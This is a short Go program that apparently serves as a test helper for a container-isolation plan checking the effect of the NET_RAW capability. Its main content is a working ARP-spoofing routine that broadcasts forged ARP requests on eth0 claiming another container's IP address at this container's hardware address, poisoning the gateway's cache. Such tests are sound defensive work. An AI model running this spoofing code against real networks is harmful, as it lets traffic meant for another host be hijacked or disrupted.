//go:build linux

// arpspoof asks on eth0 for the gateway (second argument) in the name of another
// container's address (first argument), so that the machine records that address
// at this container's hardware address. The test of plan 0043 (D, "Raw sockets") runs it
// with and without NET_RAW.
package main

import (
	"encoding/binary"
	"fmt"
	"net"
	"os"
	"syscall"
	"time"
)

func main() {
	victim, gateway := net.ParseIP(os.Args[1]).To4(), net.ParseIP(os.Args[2]).To4()
	ifi, err := net.InterfaceByName("eth0")
	check(err)
	be := func(v uint16) uint16 { return v<<8 | v>>8 } // the protocol number in network order
	fd, err := syscall.Socket(syscall.AF_PACKET, syscall.SOCK_RAW, int(be(syscall.ETH_P_ARP)))
	check(err)
	all := []byte{0xff, 0xff, 0xff, 0xff, 0xff, 0xff}
	f := append(append([]byte{}, all...), ifi.HardwareAddr...)
	f = binary.BigEndian.AppendUint16(f, syscall.ETH_P_ARP)
	f = append(f, 0, 1, 8, 0, 6, 4, 0, 1) // Ethernet, IPv4, a request
	f = append(append(f, ifi.HardwareAddr...), victim...)
	f = append(append(f, make([]byte, 6)...), gateway...)
	for range 5 { // past the kernel's one second lock of a fresh entry
		check(syscall.Sendto(fd, f, 0, &syscall.SockaddrLinklayer{Ifindex: ifi.Index, Halen: 6}))
		time.Sleep(400 * time.Millisecond)
	}
	fmt.Println("sent", ifi.HardwareAddr) // the test looks for this address
}

func check(err error) {
	if err != nil {
		fmt.Println(err)
		os.Exit(1)
	}
}
